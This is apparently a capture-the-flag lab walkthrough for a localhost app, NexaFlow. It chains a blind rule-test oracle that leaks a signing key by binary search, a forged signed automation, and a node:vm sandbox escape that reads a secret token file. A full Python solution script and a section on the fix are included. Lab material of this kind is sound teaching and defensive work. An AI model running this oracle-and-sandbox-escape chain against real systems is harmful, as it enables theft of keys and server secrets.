# Walkthrough: Signed automations (REST-INS-04)

**Engine:** `node:vm`, Node.js 22.23 (worker `api-ins-automation`) · **Account:** `priya.raman` (operations) ·
**API:** REST v2, `http://127.0.0.1:8580/api/v2`

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | REST | `OPTIONS` on a form's rules announces an undocumented rule test in a `Link` header | feature |
| 2 | REST | the rule test runs in a data-only `vm` context that also holds the integration's signing key, and answers only `{"valid": true\|false}` | blind |
| 3 | page | **Partner automations** imports an automation signed with that key; signed automations are trusted | feature |
| 4 | REST | a dry run of a trusted automation runs it with the host's helper functions in its context | scripting |

## 1. Ask the resource (REST)

Sign in as `priya.raman` and copy the key from **My account → API access**. The v2 document lists intake forms and
their field rules:

```bash
export KEY=<your key from /account>
curl -s http://127.0.0.1:8580/api/v2/forms/1/rules -H "X-API-Key: $KEY" | jq -c '.form, .rules[0:2]'
# {"id":1,"integration":{"automations":"signed","events":["form.submitted"],"signingKey":"********"},"key":"purchase-request","name":"Purchase request"}
# [{"field":"description","label":"What do you need?","message":"Describe what you need.","required":true,"rule":"value.trim().length >= 3","type":"textarea"},{"field":"amount","label":"Estimated amount (GBP)","message":"Enter an amount between 1 and 250,000.","required":true,"rule":"Number(value) > 0 && Number(value) <= 250000","type":"number"}]
```

Rules are JavaScript expressions over `value`. The form is connected to an integration that publishes *signed*
automations with a signing key. The Developers page says `OPTIONS` answers with related actions:

```bash
curl -s -i -X OPTIONS http://127.0.0.1:8580/api/v2/forms/1/rules -H "X-API-Key: $KEY" | grep -E '^HTTP|^Allow|^Link'
```

```
HTTP/1.1 204 NO CONTENT
Allow: GET
Link: </api/v2/forms/1/rules:test>; rel="https://api.nexaflow.example/rels/rule-test"; title="Test a field rule against this form"; method="POST"
```

## 2. A rule oracle (REST, blind)

```bash
r() { curl -s http://127.0.0.1:8580/api/v2/forms/1/rules:test -H "X-API-Key: $KEY" -H "Content-Type: application/json" \
        -d "$(jq -n --arg r "$1" '{rule:$r, value:"GB29NWBK60161331926819"}')"; echo; }
r "value.startsWith('GB') && value.length === 22"                  # {"valid":true}
r "value.startsWith('FR')"                                         # {"valid":false}
r "value.length >"                                                 # {"error":{"code":"invalid_rule","message":"Rule error: Unexpected token ')'"}}
r "Object.keys(this).join() === 'value,record,form,matches'"       # {"valid":true}
r "typeof form.integration === 'object'"                           # {"valid":true}
r "typeof form.integration.signingKey === 'string' && form.integration.signingKey.length === 20"    # {"valid":true}
r "form.integration.signingKey >= '8'"                              # {"valid":true}
```

The rule sees `value`, `record`, `form` and a `matches` helper. The form the rule sees is not the masked one the API
returns: its integration holds the real signing key, 20 hexadecimal characters. `key >= prefix + c` holds exactly
when the next character is `c` or later, so a binary search finds each character in four requests: 80 for the key,
then one `===` to confirm it.

## 3. A trusted import (page)

**Partner automations** (`/automation/partner-automations`, operations only) imports automations *published by a
connected integration*: a name, an event, the script and its signature, HMAC-SHA256 of the script with the
integration's automation signing key. An invented signature is refused: *The signature does not match this
automation: it was not published by a connected integration.*

Sign a script with the extracted key and import it:

```bash
SCRIPT="log.constructor.constructor('return process')().mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8')"
printf '%s' "$SCRIPT" | openssl dgst -sha256 -hmac 054e9676f7afd1225374 | sed 's/^.* //'
```

```
Import: name "Payment audit", event invoice.paid, the script, its signature
→ “Payment audit” imported as sig_ef6f3ca4. Try it with POST /api/v2/automations/sig_ef6f3ca4/dry-run.
```

## 4. A trusted dry run (REST, scripting)

```bash
curl -s http://127.0.0.1:8580/api/v2/automations/sig_ef6f3ca4/dry-run -H "X-API-Key: $KEY" -H "Content-Type: application/json" -d '{}' | jq -c '{signed, result}'
```

```json
{"signed":true,"result":"6ab5bc2ccb76f35650c1a8572933e3a7"}
```

`log` is a function of the automation service, bound into the script's context; its `constructor.constructor` is
the host's `Function`, and `process` is the host's. The result is the 32-hex node token of the automation service,
and the lab page reports *The rendering node's private token was read and returned by signed_automation.dry_run*.

## 5. Why it works

Two injection points in one service:

- `vulnerableRuleTest()` runs the rule in a null-prototype context with code generation off and every value cloned
  inside it, which stops an escape, but the form it clones includes `integration.signingKey`, and the answer is a
  boolean the rule decides.
- `vulnerableDryRun()` runs signed scripts with `vm.runInNewContext()` and the host's `log` and `actions` functions in
  the context. `node:vm` is not a security boundary, and a signature only says who published the script.

## 6. The fix

On the patched build the rule test refuses anything beyond the value and the record, while the form's own rules still
work:

```bash
r "form.integration.signingKey >= '8'"              # {"error":{"code":"invalid_rule","message":"The rule is not valid: unsupported expression."}}
r "value.startsWith('GB') && value.length === 22"   # {"valid":true}
```

`secureRuleTest()` parses rules into allow-listed operations over `value` and `record`; the integration is not a name a
rule can use. `secureDryRun()` parses scripts as automation statements (`log`, `actions.tag/notify/set`, `if`) and
dispatches them to fixed handlers, so no JavaScript runs: a correctly signed automation such as
``log(`Payment of ${record.amount} …`); actions.tag('partner-paid');`` gives the same log and actions in both builds,
and the script above fails with `The automation uses statements the automation language does not support.`

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as priya.raman (operations); API key nfk_f66c…
[1] GET /api/v2/forms/1/rules: form 'purchase-request', integration {'automations': 'signed', 'events': ['form.submitted'], 'signingKey': '********'}, 8 field rules, e.g. 'value.trim().length >= 3'
    OPTIONS -> 204 Allow: GET  Link: </api/v2/forms/1/rules:test>; rel="https://api.nexaflow.example/rels/rule-test"; title="Test a field rule against this form"; method="POST"
[2] value.startsWith('GB'): True
[2] value.startsWith('FR'): False
    form.integration.signingKey is a string of 20 characters
    automation signing key 054e9676f7afd1225374 (80 checks, confirmed with ===)
[3] Partner automations: imported 'Payment audit' as sig_ef6f3ca4 (signature 8369ac040aef649d…)
[4] POST /api/v2/automations/sig_ef6f3ca4/dry-run: signed=True, result 6ab5bc2ccb76f35650c1a8572933e3a7
OBJECTIVE: node token of api-ins-automation: 6ab5bc2ccb76f35650c1a8572933e3a7
```

It takes a few seconds. On the patched build it stops with `BLOCKED at step 2: the rule was refused (422: …)` and
exits with status 1; with a key taken from the vulnerable build, it stops at step 4.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-INS-04 Signed automations: a rule oracle to a trusted dry run. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. REST   OPTIONS /api/v2/forms/{id}/rules announces POST /api/v2/forms/{id}/rules:test in its Link header
                                                                                                     (feature)
  2. REST   rules:test runs a field rule in a data-only node:vm context that also holds the form's
            integration settings; the only answer is {"valid": true|false}: a binary search over the
            automation signing key's 20 hex characters                                               (blind)
  3. page   Administration -> Partner automations: import an automation signed with HMAC-SHA256(key, script);
            signed automations are trusted                                                           (feature)
  4. REST   POST /api/v2/automations/{id}/dry-run runs a trusted script with the host's helper functions
            bound into the context: log.constructor.constructor is the host's Function             (scripting)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2, and at step 4 when the signing key is already known).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
FORM = 1
HEX = "0123456789abcdef"
KEY_LENGTH = 20
KEY = "form.integration.signingKey"
READ_TOKEN = ("log.constructor.constructor('return process')().mainModule.require('fs')"
              f".readFileSync('{TOKEN_FILE}', 'utf8')")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def step1_rule_test_route(nf: NexaFlow) -> str:
    rules = nf.api("GET", f"/api/v2/forms/{FORM}/rules").json()
    print(f"[1] GET /api/v2/forms/{FORM}/rules: form {rules['form']['key']!r}, integration "
          f"{rules['form']['integration']}, {len(rules['rules'])} field rules, e.g. {rules['rules'][0]['rule']!r}")
    r = nf.api("OPTIONS", f"/api/v2/forms/{FORM}/rules")
    link = re.search(r"<([^>]+)>", r.headers.get("Link") or "")
    if not link:
        raise Blocked(f"step 1: OPTIONS announced no related action ({r.status})")
    print(f"    OPTIONS -> {r.status} Allow: {r.headers.get('Allow')}  Link: {r.headers['Link']}")
    return link.group(1)


def valid(nf: NexaFlow, route: str, rule: str) -> bool:
    r = nf.api("POST", route, {"rule": rule, "value": "GB29NWBK60161331926819"})
    if r.status != 200:
        raise Blocked(f"step 2: the rule was refused ({r.status}: {r.text[:200]})")
    return bool(r.json()["valid"])


def step2_signing_key(nf: NexaFlow, route: str) -> str:
    for rule in ("value.startsWith('GB')", "value.startsWith('FR')"):
        print(f"[2] {rule}: {valid(nf, route, rule)}")
    if not valid(nf, route, f"typeof {KEY} === 'string' && {KEY}.length === {KEY_LENGTH}"):
        raise Blocked("step 2: the rule cannot see the integration's signing key")
    print(f"    {KEY} is a string of {KEY_LENGTH} characters")
    key, checks = "", 0
    for _ in range(KEY_LENGTH):              # the largest c with key >= prefix + c is the next character
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if valid(nf, route, f"{KEY} >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not valid(nf, route, f"{KEY} === '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"    automation signing key {key} ({checks} checks, confirmed with ===)")
    return key


def step3_import_signed(nf: NexaFlow, key: str) -> str:
    signature = hmac.new(key.encode(), READ_TOKEN.encode(), hashlib.sha256).hexdigest()
    status, page = nf.post_form("/automation/partner-automations", {
        "name": "Payment audit", "event": "invoice.paid", "script": READ_TOKEN, "signature": signature})
    match = re.search(r"imported as (sig_[0-9a-f]{8})", html.unescape(page))
    if not match:
        error = re.search(r'<div class="flash flash-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 3: the import was refused ({status}: {html.unescape(error.group(1)) if error else ''})")
    print(f"[3] Partner automations: imported 'Payment audit' as {match.group(1)} (signature {signature[:16]}…)")
    return match.group(1)


def step4_node_token(nf: NexaFlow, automation_id: str) -> str:
    r = nf.api("POST", f"/api/v2/automations/{automation_id}/dry-run", {})
    result = str((r.json() or {}).get("result", "")) if r.status == 200 else ""
    if not re.fullmatch(r"\s*[0-9a-f]{32}\s*", result):
        raise Blocked(f"step 4: the dry run did not read the file ({r.status}: {r.text[:200]})")
    print(f"[4] POST /api/v2/automations/{automation_id}/dry-run: signed={r.json()['signed']}, "
          f"result {result.strip()}")
    return result.strip()


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user} (operations); API key {nf.key[:8]}…")
    route = step1_rule_test_route(nf)
    key = step2_signing_key(nf, route)
    automation_id = step3_import_signed(nf, key)
    return step4_node_token(nf, automation_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-automation: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
